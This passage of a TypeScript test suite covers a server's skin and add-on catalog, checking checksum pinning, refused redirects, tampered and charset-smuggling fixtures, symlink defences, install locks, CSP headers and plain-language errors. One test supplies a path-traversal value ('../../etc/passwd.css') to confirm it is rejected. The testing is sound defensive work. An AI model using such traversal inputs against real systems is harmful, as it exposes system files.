  cat.setDown(true);
  const refreshedOffline = await api.post("/os/api/catalog/refresh", {});
  assert.equal(refreshedOffline.status, 200);
  assert.equal(refreshedOffline.data.offline, true);
  assert.ok(cat.requests.length > reqCountBeforeGet);
  cat.setDown(false);

  // 4. Redirects refused
  cat.setRedirect(`${cat.base}/catalog.json`);
  assert.equal((await api.post("/os/api/catalog/refresh", {})).data.offline, true);
  cat.setRedirect(null);
  // a refused answer (a redirect, an error) closes its connection at once: never drained while the server keeps sending
  for (const status of [302, 500]) {
    cat.setStream(status);
    assert.equal((await api.post("/os/api/catalog/refresh", {})).data.offline, true);
    for (let i = 0; i < 40 && cat.streaming() > 0; i++) await new Promise((r) => setTimeout(r, 25));
    assert.equal(cat.streaming(), 0, `a ${status} answer's connection was closed, not drained`);
  }
  cat.setStream(null);
  await api.post("/os/api/catalog/refresh", {});

  // 5. Skin install requires exact commit + sha256 pin (400 if omitted, 409 if mismatched); reserved "host" refused
  assert.equal((await api.post("/os/api/catalog/skins/install", { id: "host", commit: PINNED_COMMIT, sha256: fixture.digests.slate })).status, 400);
  assert.equal((await api.del("/os/api/catalog/skins/host")).status, 400);
  assert.equal((await api.post("/os/api/catalog/skins/install", { id: "midnight-slate" })).status, 400);
  assert.equal((await api.post("/os/api/catalog/skins/install", { id: "midnight-slate", commit: OTHER_COMMIT, sha256: fixture.digests.slate })).status, 409);
  assert.equal((await api.post("/os/api/catalog/skins/install", { id: "midnight-slate", commit: PINNED_COMMIT, sha256: "f".repeat(64) })).status, 409);

  // 6. Tampered, Shift_JIS charset smuggling, UTF-16 BOM, invalid UTF-8, CSS/SVG bypasses all refused BEFORE touching disk (plain-English error!)
  const tampered = await api.post("/os/api/catalog/skins/install", { id: "tampered-skin", commit: PINNED_COMMIT, sha256: fixture.digests.tamperedSkin });
  assert.equal(tampered.status, 400);
  assert.match(tampered.data.error, /checksum/i);
  assert.equal(existsSync(join(box.dir, "data", "skins")), false);

  for (const [badId, digest] of [
    ["tracker-css", fixture.digests.trackerCss],
    ["charset-css", fixture.digests.charsetCss],
    ["bom-css", fixture.digests.bomCss],
    ["bad-utf8", fixture.digests.badUtf8],
    ["tracker-svg", fixture.digests.trackerSvg],
  ] as const) {
    const r = await api.post("/os/api/catalog/skins/install", { id: badId, commit: PINNED_COMMIT, sha256: digest });
    assert.equal(r.status, 400, `${badId} must be refused`);
    assert.equal(r.data.error.includes("skin.css:"), false, "technical code detail must stay in server log, not UI error");
    assert.equal(existsSync(join(box.dir, "data", "skins")), false, `nothing written to disk for ${badId}`);
  }

  // somebody else's skin off the official list is colors, corners and lettering, or it isn't taken at all
  const hides = await api.post("/os/api/catalog/skins/install", { id: "hides-no", commit: PINNED_COMMIT, sha256: fixture.digests.hidesNo });
  assert.deepEqual([hides.status, hides.data.error], [400, "This skin was refused because it changes more than colors, corners and lettering."]);
  assert.equal(existsSync(join(box.dir, "data", "skins")), false);
  assert.equal((await api.post("/os/api/catalog/skins/install", { id: "sent-in", commit: PINNED_COMMIT, sha256: fixture.digests.sentIn })).status, 200);
  assert.equal((await api.del("/os/api/catalog/skins/sent-in")).status, 200);

  const badSkin = await api.post("/os/api/catalog/skins/install", { id: "broken-skin", commit: PINNED_COMMIT, sha256: fixture.digests.broken });
  assert.equal(badSkin.status, 400);
  assert.equal(existsSync(join(box.dir, "data", "skins", "broken-skin")), false);

  // 7. Manual folder AND symlinked folder (even one pointing at a folder with .catalog-meta.json) refused with 409
  const manualDir = join(box.dir, "data", "skins", "midnight-slate");
  mkdirSync(manualDir, { recursive: true });
  writeFileSync(join(manualDir, "skin.json"), JSON.stringify({ name: "My Manual Skin" }));
  assert.equal((await api.post("/os/api/catalog/skins/install", { id: "midnight-slate", commit: PINNED_COMMIT, sha256: fixture.digests.slate })).status, 409);
  assert.equal((await api.del("/os/api/catalog/skins/midnight-slate")).status, 409);
  rmSync(manualDir, { recursive: true, force: true });

  const outsideTarget = mkdtempSync(join(tmpdir(), "bwos-symlink-skin-"));
  cleanups.push(() => rmSync(outsideTarget, { recursive: true, force: true }));
  writeFileSync(join(outsideTarget, "skin.json"), JSON.stringify({ name: "Outside" }));
  writeFileSync(join(outsideTarget, ".catalog-meta.json"), JSON.stringify({ id: "midnight-slate" }));
  symlinkSync(outsideTarget, manualDir);
  assert.equal((await api.post("/os/api/catalog/skins/install", { id: "midnight-slate", commit: PINNED_COMMIT, sha256: fixture.digests.slate })).status, 409);
  assert.equal((await api.del("/os/api/catalog/skins/midnight-slate")).status, 409);
  assert.equal(existsSync(join(outsideTarget, "skin.json")), true, "symlink target untouched");
  rmSync(manualDir, { force: true });

  // 8. Concurrent same-id skin installs serialize via per-id lock ([200, 409]); skin CSS & SVG serve charset=utf-8 + sandbox CSP
  cat.requests.length = 0;
  cat.setDelay("/skins/midnight-slate/", 150);
  const [s1, s2] = await Promise.all([
    api.post("/os/api/catalog/skins/install", { id: "midnight-slate", commit: PINNED_COMMIT, sha256: fixture.digests.slate }),
    api.post("/os/api/catalog/skins/install", { id: "midnight-slate", commit: PINNED_COMMIT, sha256: fixture.digests.slate }),
  ]);
  cat.setDelay(null, 0);
  assert.deepEqual([s1.status, s2.status].sort((a, b) => a - b), [200, 409], "concurrent same-skin installs must serialize");
  assert.ok(cat.requests.some((r) => r.path === "/skins/midnight-slate/skin.css" && r.ref === PINNED_COMMIT));
  assert.ok(cat.requests.every((r) => r.auth === undefined));

  const activated = await api.post("/os/api/catalog/skins/activate", { id: "midnight-slate" });
  assert.equal(activated.status, 200);
  assert.equal(activated.data.activeSkin, "midnight-slate");
  assert.equal((await api.get("/os/api/config")).data.skin.name, "Midnight Slate");

  const cssRes = await fetch(`${box.base}/os/skin/skin.css`);
  assert.equal(cssRes.status, 200);
  assert.equal(cssRes.headers.get("content-type"), "text/css; charset=utf-8");

  const svgRes = await fetch(`${box.base}/os/skin/logo.svg`);
  assert.equal(svgRes.status, 200);
  assert.equal(svgRes.headers.get("content-type"), "image/svg+xml; charset=utf-8");
  const csp = svgRes.headers.get("content-security-policy") ?? "";
  assert.match(csp, /default-src 'none'/);
  assert.match(csp, /\bsandbox\b/);

  const iconSvgRes = await fetch(`${box.base}/icons/favicon.svg`);
  assert.equal(iconSvgRes.status, 200);
  assert.equal(iconSvgRes.headers.get("content-type"), "image/svg+xml; charset=utf-8");
  assert.match(iconSvgRes.headers.get("content-security-policy") ?? "", /\bsandbox\b/);

  assert.equal((await fetch(`${box.base}/os/skin/.catalog-meta.json`)).status, 404);

  const removed = await api.del("/os/api/catalog/skins/midnight-slate");
  assert.equal(removed.status, 200);
  assert.equal((await api.get("/os/api/config")).data.skin, null);

  // 9. Stale offline cache (>24h old) refuses skin installs (503)
  const staleBox = await sandbox();
  mkdirSync(join(staleBox.dir, "data"), { recursive: true, mode: 0o700 });
  writeFileSync(join(staleBox.dir, "data", "catalog-cache.json"), JSON.stringify({
    source: cat.base,
    fetchedAt: new Date(Date.now() - 25 * 60 * 60 * 1000).toISOString(),
    doc: JSON.parse(fixture.files["/catalog.json"].toString("utf8")),
  }));
  cat.setDown(true);
  const staleSrv = await start(staleBox, {
    BWOS_CATALOG_URL: `${cat.base}/catalog.json`,
    BWOS_CATALOG_NO_BUILD: "1",
  });
  servers.push(staleSrv);
  const staleApi = client(staleBox);
  const staleInstall = await staleApi.post("/os/api/catalog/skins/install", { id: "midnight-slate", commit: PINNED_COMMIT, sha256: fixture.digests.slate });
  assert.equal(staleInstall.status, 503);
  assert.match(staleInstall.data.error, /24 hours old/i);
  cat.setDown(false);
});

test("add-ons: off by default, consent bound to commit+sha256, lock race, official-only gate, sync/uninstall, managed host", async () => {
  const fixture = makeCatalogFixture();
  const cat = await startCatalogServer(fixture.files);
  const repoCopy = makeFakeRepoCopy();

  // A. Default config (allowAddonInstalls NOT enabled): add-on install refused (409)
  const defaultBox = await sandbox();
  configure(defaultBox, (c) => { c.updates = { managed: false }; });
  const defaultSrv = await start(defaultBox, {
    BWOS_CATALOG_URL: cat.base,
    BWOS_CATALOG_REPO_ROOT: repoCopy,
    BWOS_CATALOG_ALLOW_TEST_SOURCE: "1",
    BWOS_CATALOG_NO_BUILD: "1",
  }, undefined, "server/start.ts");
  servers.push(defaultSrv);
  const defaultApi = client(defaultBox);
  assert.equal((await defaultApi.get("/os/api/catalog")).data.canInstallAddons, false);
  const offRes = await defaultApi.post("/os/api/catalog/addons/install", {
    id: "hello",
    confirmedCodeExecution: true,
    commit: PINNED_COMMIT,
    sha256: fixture.digests.hello,
  });
  assert.equal(offRes.status, 409);
  assert.match(offRes.data.error, /turned off/i);

  // B. Opted-in via config.catalog.allowAddonInstalls: true
  const box = await sandbox();
  configure(box, (c) => {
    c.updates = { managed: false };
    c.catalog = { allowAddonInstalls: true };
  });
  const srv = await start(box, {
    BWOS_CATALOG_URL: cat.base,
    BWOS_CATALOG_REPO_ROOT: repoCopy,
    BWOS_CATALOG_ALLOW_TEST_SOURCE: "1",
    BWOS_CATALOG_NO_BUILD: "1",
  }, undefined, "server/start.ts");
  servers.push(srv);
  const api = client(box);
  assert.equal((await api.get("/os/api/catalog")).data.canInstallAddons, true);

  // 1. Missing consent or missing commit/sha256 refused (400)
  assert.equal((await api.post("/os/api/catalog/addons/install", { id: "hello" })).status, 400);
  const noDigest = await api.post("/os/api/catalog/addons/install", { id: "hello", confirmedCodeExecution: true });
  assert.equal(noDigest.status, 400);
  assert.match(noDigest.data.error, /commit and checksum/i);

  // 2. Mismatched commit or sha256 refused (409 — consent bound to exact reviewed revision)
  assert.equal((await api.post("/os/api/catalog/addons/install", {
    id: "hello", confirmedCodeExecution: true, commit: OTHER_COMMIT, sha256: fixture.digests.hello,
  })).status, 409);
  assert.equal((await api.post("/os/api/catalog/addons/install", {
    id: "hello", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: "f".repeat(64),
  })).status, 409);

  // 3. Non-official / community add-on refused (403), zero files written
  assert.equal((await api.post("/os/api/catalog/addons/install", {
    id: "community-mod", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: fixture.digests.community,
  })).status, 403);
  assert.equal(existsSync(join(repoCopy, "addons", "community-mod")), false);

  // 4. Tampered add-on checksum & unsafe process.env lint refused before writing to disk, in fixed plain words (never
  //    the download's own error, a file name or a path)
  const tamperedAddon = await api.post("/os/api/catalog/addons/install", {
    id: "tampered-addon", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: fixture.digests.tamperedAddon,
  });
  assert.equal(tamperedAddon.status, 400);
  assert.equal(tamperedAddon.data.error, "This add-on's download did not match its verified checksum, so nothing was installed.");
  assert.equal(tamperedAddon.data.plain, true, "the server marks its own words plain");
  assert.equal(existsSync(join(repoCopy, "addons", "tampered-addon")), false);

  const unsafe = await api.post("/os/api/catalog/addons/install", {
    id: "unsafe-env", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: fixture.digests.unsafeEnv,
  });
  assert.equal(unsafe.status, 400);
  assert.equal(unsafe.data.error, "This add-on was refused by the safety check: it starts programs or reads settings in a way add-ons may not.");
  assert.doesNotMatch(unsafe.data.error, /\.tsx?\b|process\.env|\//);
  assert.equal(unsafe.data.plain, true);
  // a request the server can't read: the fixed sentence, not marked plain, never the parser's own words
  const garbled = await api.raw("POST", "/os/api/catalog/addons/install", new TextEncoder().encode("{\"id\": hello"), { "content-type": "application/json" });
  assert.equal(garbled.status, 400);
  assert.deepEqual(garbled.data, { error: "Something went wrong on your OS. Try again in a moment." });
  assert.equal(existsSync(join(repoCopy, "addons", "unsafe-env")), false);

  // 5. Exclusive lock acquired BEFORE first await: two concurrent installs cannot race ([200, 409])
  cat.requests.length = 0;
  cat.setDelay("/addons/hello/", 200);
  const [r1, r2] = await Promise.all([
    api.post("/os/api/catalog/addons/install", { id: "hello", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: fixture.digests.hello }),
    api.post("/os/api/catalog/addons/install", { id: "hello", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: fixture.digests.hello }),
  ]);
  cat.setDelay(null, 0);
  assert.deepEqual([r1.status, r2.status].sort((a, b) => a - b), [200, 409]);

  assert.ok(cat.requests.some((r) => r.path === "/addons/hello/server.ts" && r.ref === PINNED_COMMIT));
  assert.equal(existsSync(join(repoCopy, "addons", "hello", "addon.json")), true);
  const defsAfter = readFileSync(join(repoCopy, "addons", "defs.ts"), "utf8");
  assert.ok(defsAfter.includes("./hello/addon.ts"));
  assert.ok(defsAfter.includes("./branch-only/addon.ts"));

  // 6. Branch add-on cannot be removed via catalog (409); catalog add-on removes cleanly
  assert.equal((await api.del("/os/api/catalog/addons/branch-only")).status, 409);
  assert.equal((await api.del("/os/api/catalog/addons/hello")).status, 200);
  assert.equal(existsSync(join(repoCopy, "addons", "hello")), false);
  assert.ok(!readFileSync(join(repoCopy, "addons", "defs.ts"), "utf8").includes("./hello/addon.ts"));
  assert.ok(readFileSync(join(repoCopy, "addons", "defs.ts"), "utf8").includes("./branch-only/addon.ts"));

  // 7. Unofficial third-party catalog URL: cannot badge entries official, hides add-ons, refuses add-on installs (403)
  const thirdPartyBox = await sandbox();
  configure(thirdPartyBox, (c) => {
    c.updates = { managed: false };
    c.catalog = { allowAddonInstalls: true };
  });
  const thirdPartySrv = await start(thirdPartyBox, {
    BWOS_CATALOG_URL: cat.base,
    BWOS_CATALOG_REPO_ROOT: repoCopy,
    BWOS_CATALOG_NO_BUILD: "1",
  }, undefined, "server/start.ts");
  servers.push(thirdPartySrv);
  const thirdPartyApi = client(thirdPartyBox);
  const thirdList = await thirdPartyApi.get("/os/api/catalog");
  assert.equal(thirdList.data.canInstallAddons, false);
  assert.equal(thirdList.data.skins.find((s: any) => s.id === "midnight-slate")?.official, false);
  assert.equal(thirdList.data.addons.some((a: any) => a.id === "hello"), false);
  assert.equal((await thirdPartyApi.post("/os/api/catalog/addons/install", {
    id: "hello", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: fixture.digests.hello,
  })).status, 403);

  // 8. Push-deployed managed host refuses add-on install cleanly (409) even when allowAddonInstalls is true
  const managedBox = await sandbox();
  configure(managedBox, (c) => {
    c.updates = { managed: true };
    c.catalog = { allowAddonInstalls: true };
  });
  const managedSrv = await start(managedBox, {
    BWOS_CATALOG_URL: cat.base,
    BWOS_CATALOG_REPO_ROOT: repoCopy,
    BWOS_CATALOG_ALLOW_TEST_SOURCE: "1",
    BWOS_CATALOG_NO_BUILD: "1",
  }, undefined, "server/start.ts");
  servers.push(managedSrv);
  const managedApi = client(managedBox);
  assert.equal((await managedApi.get("/os/api/catalog")).data.canInstallAddons, false);
  assert.equal((await managedApi.post("/os/api/catalog/addons/install", {
    id: "hello", confirmedCodeExecution: true, commit: PINNED_COMMIT, sha256: fixture.digests.hello,
  })).status, 409);
});

test("a host skin that fails its check is described in plain words, never the check's own findings", async () => {
  const box = await sandbox();
  const dir = mkdtempSync(join(tmpdir(), "bwos-host-skin-"));
  writeFileSync(join(dir, "skin.json"), JSON.stringify({ name: "Broken Host", css: "../../etc/passwd.css", defaultTheme: "purple" }));
  configure(box, (c) => { c.updates = { managed: false }; c.skin = dir; });
  const srv = await start(box, { BWOS_DIST: fakeDist(box), BWOS_CATALOG_URL: "http://127.0.0.1:9/catalog.json", BWOS_CATALOG_REPO_ROOT: makeFakeRepoCopy(), BWOS_CATALOG_ALLOW_TEST_SOURCE: "1", BWOS_CATALOG_NO_BUILD: "1" });
  servers.push(srv);
  const api = client(box);
  const list = await api.get("/os/api/catalog");
  assert.equal(list.status, 200);
  const PROBLEM = "The skin set in this OS's settings didn't pass the skin check, so it can't be switched on. Ask whoever runs this OS to look at its files.";
  assert.deepEqual([list.data.hostSkin.valid, list.data.hostSkin.problem, "errors" in list.data.hostSkin], [false, PROBLEM, false]);
  const on = await api.post("/os/api/catalog/skins/activate", { id: "host" });
  assert.equal(on.status, 400);
  assert.deepEqual(on.data, { error: PROBLEM, plain: true });
  assert.doesNotMatch(JSON.stringify([list.data, on.data]), /passwd|purple|\/etc|skin\.json|\.css\b|must be/, "nothing the check found reaches the screen");
  rmSync(dir, { recursive: true, force: true });
});
